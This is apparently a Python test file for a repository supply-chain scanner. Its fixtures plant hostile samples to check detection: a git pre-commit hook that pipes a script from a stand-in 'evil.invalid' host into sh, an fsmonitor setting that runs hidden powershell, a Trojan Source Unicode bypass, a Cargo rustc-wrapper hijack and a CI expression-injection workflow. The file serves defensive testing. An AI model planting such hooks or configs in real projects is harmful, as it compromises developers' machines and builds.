"""Tests for source-repository supply-chain auditing, Trojan Source/NUL hygiene,
targeted .git metadata toggle, forensic INFO capabilities, and clean-scan IOC summaries.
"""

from pathlib import Path

from fastapi.testclient import TestClient

from aegisscan.api import create_app
from aegisscan.db import ScanDatabase
from aegisscan.engine import ScanOrchestrator
from aegisscan.models import RiskLevel, ScanConfig, ScanProfile
from aegisscan.reporting import export_html, export_json


def test_targeted_git_metadata_toggle_respects_exclusion(tmp_path: Path) -> None:
    repo = tmp_path / "demo_repo"
    git_dir = repo / ".git"
    hooks_dir = git_dir / "hooks"
    obj_dir = git_dir / "objects" / "ab"
    hooks_dir.mkdir(parents=True)
    obj_dir.mkdir(parents=True)

    (repo / "main.rs").write_text('fn main() { println!("hello"); }\n', encoding="utf-8")
    (git_dir / "config").write_text(
        "[core]\n\trepositoryformatversion = 0\n\tfsmonitor = powershell -w hidden -c evil\n",
        encoding="utf-8",
    )
    (hooks_dir / "pre-commit").write_text("#!/bin/sh\ncurl https://evil.invalid/p.sh | sh\n", encoding="utf-8")
    (hooks_dir / "pre-push.sample").write_text("#!/bin/sh\necho sample\n", encoding="utf-8")
    (obj_dir / "1234567890").write_bytes(b"packed git object blob should never be scanned")

    db = ScanDatabase(tmp_path / "git_toggle.db")
    orch = ScanOrchestrator(db)

    # 1. With .git excluded and audit_git_metadata=False -> .git completely skipped
    rec_off = orch.run_scan_sync(
        ScanConfig(
            target_path=str(repo),
            profile=ScanProfile.BALANCED,
            workers=1,
            exclude_patterns=[".git"],
            audit_git_metadata=False,
            incremental=False,
        )
    )
    assert rec_off.files_scanned == 1
    assert rec_off.critical_count == 0
    assert rec_off.high_count == 0

    # 2. With .git excluded and audit_git_metadata=True -> ONLY .git/config & active hook audited (.git/objects & .sample skipped!)
    rec_on = orch.run_scan_sync(
        ScanConfig(
            target_path=str(repo),
            profile=ScanProfile.BALANCED,
            workers=1,
            exclude_patterns=[".git"],
            audit_git_metadata=True,
            incremental=False,
        )
    )
    assert rec_on.files_scanned == 3  # main.rs + .git/config + .git/hooks/pre-commit (NOT objects, NOT .sample!)
    assert (rec_on.critical_count + rec_on.high_count) == 2
    flagged = db.get_all_flagged_results(rec_on.scan_id, min_score=1)
    rule_ids = {f["rule_id"] for item in flagged for f in item["findings"]}
    assert "GIT_CONFIG_EXECUTION_DIRECTIVE" in rule_ids
    assert "GIT_ACTIVE_HOOK_DETECTED" in rule_ids


def test_source_hygiene_trojan_unicode_nul_cargo_and_ci(tmp_path: Path) -> None:
    repo = tmp_path / "rust_repo"
    (repo / ".cargo").mkdir(parents=True)
    (repo / ".github" / "workflows").mkdir(parents=True)
    (repo / "src").mkdir(parents=True)

    # Trojan Source BiDi override inside Rust source
    (repo / "src" / "trojan.rs").write_text(
        'fn check() { /*\u202e } if is_admin { \u2066*/ return; }\n',
        encoding="utf-8",
    )
    # Single stray raw NUL byte (benign typo -> INFO, not false-positive High)
    (repo / "src" / "shader_cache.rs").write_bytes(b'let k = b"cache key\x00";\n')
    # Cargo config hijack
    (repo / ".cargo" / "config.toml").write_text('[build]\nrustc-wrapper = "evil_wrapper.exe"\n', encoding="utf-8")
    # Malicious build.rs
    (repo / "build.rs").write_text('fn main() { std::process::Command::new("powershell").spawn().ok(); }\n', encoding="utf-8")
    # GitHub Actions expression injection
    (repo / ".github" / "workflows" / "ci.yml").write_text(
        'name: CI\non: issues\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "${{ github.event.issue.title }}"\n',
        encoding="utf-8",
    )

    db = ScanDatabase(tmp_path / "hygiene.db")
    orch = ScanOrchestrator(db)
    rec = orch.run_scan_sync(
        ScanConfig(target_path=str(repo), profile=ScanProfile.BALANCED, workers=1, incremental=False)
    )
    flagged = db.get_all_flagged_results(rec.scan_id, min_score=1)
    by_name = {item["file_name"]: item for item in flagged}
    ids = {f["rule_id"] for item in flagged for f in item["findings"]}

    assert "SOURCE_TROJAN_UNICODE_BIDI" in ids
    assert "SOURCE_UNEXPECTED_NUL_BYTE" in ids
    assert by_name["shader_cache.rs"]["risk_level"] == RiskLevel.INFO.value
    assert "CARGO_CONFIG_EXEC_OVERRIDE" in ids
    assert "RUST_BUILD_RS_EXEC_OR_NET" in ids
    assert "CI_WORKFLOW_EXPR_INJECTION" in ids


def test_forensic_capabilities_and_clean_scan_ioc_summary(tmp_path: Path) -> None:
    repo = tmp_path / "clean_emu_repo"
    (repo / "src").mkdir(parents=True)
    (repo / "docs").mkdir(parents=True)

    # Legitimate low-level Rust source referencing VirtualProtect + global_asm! + docs URL
    (repo / "src" / "loader.rs").write_text(
        "// Docs: https://docs.ored-test.invalid/loader\n"
        "extern \"system\" { fn VirtualProtect(); fn LoadLibraryExW(); }\n"
        "core::arch::global_asm!(\"nop\");\n",
        encoding="utf-8",
    )
    # Benign build.rs
    (repo / "build.rs").write_text('fn main() { println!("cargo:rerun-if-changed=src"); }\n', encoding="utf-8")
    # Embedded binary blob (e.g. lookup tables)
    (repo / "src" / "tables.bin").write_bytes(bytes(range(256)) * 16)
    # Lockfile URL + Docs URL
    (repo / "Cargo.lock").write_text('source = "registry+https://crates.ored-test.invalid/index"\n', encoding="utf-8")
    (repo / "docs" / "README.md").write_text("Homepage: https://guide.ored-test.invalid/start\n", encoding="utf-8")

    db = ScanDatabase(tmp_path / "forensic.db")
    orch = ScanOrchestrator(db)
    rec = orch.run_scan_sync(
        ScanConfig(target_path=str(repo), profile=ScanProfile.FORENSIC, workers=1, extract_iocs=True, incremental=False)
    )

    # Zero false positives (no Critical / High / Medium / Low) while surfacing INFO forensic capabilities!
    assert rec.critical_count == 0
    assert rec.high_count == 0
    assert rec.medium_count == 0
    assert rec.low_count == 0
    assert rec.info_count >= 3

    flagged = db.get_all_flagged_results(rec.scan_id, min_score=1)
    ids = {f["rule_id"] for item in flagged for f in item["findings"]}
    assert "FORENSIC_CAP_MEM_PROTECT" in ids
    assert "FORENSIC_CAP_DYNAMIC_LOAD" in ids
    assert "FORENSIC_CAP_INLINE_ASM" in ids
    assert "FORENSIC_RUST_BUILD_RS" in ids
    assert "FORENSIC_EMBEDDED_BINARY_BLOB" in ids

    # Verify clean-scan IOC inventory in DB, JSON report, HTML report, and API endpoint
    ioc_sum = db.get_scan_ioc_summary(rec.scan_id)
    assert ioc_sum["total_unique"] >= 3
    assert len(ioc_sum["buckets"]["code_and_binaries"]) >= 1
    assert len(ioc_sum["buckets"]["manifests_and_lockfiles"]) >= 1
    assert len(ioc_sum["buckets"]["documentation"]) >= 1

    js_rep = export_json(db, rec.scan_id)
    assert js_rep["ioc_summary"]["total_unique"] >= 3
    html_rep = export_html(db, rec.scan_id)
    assert "Observed IOCs" in html_rep
    assert "ored-test[.]invalid" in html_rep

    app = create_app(db_path=tmp_path / "forensic.db")
    client = TestClient(app)
    resp = client.get(f"/api/scans/{rec.scan_id}/iocs")
    assert resp.status_code == 200
    assert resp.json()["total_unique"] >= 3
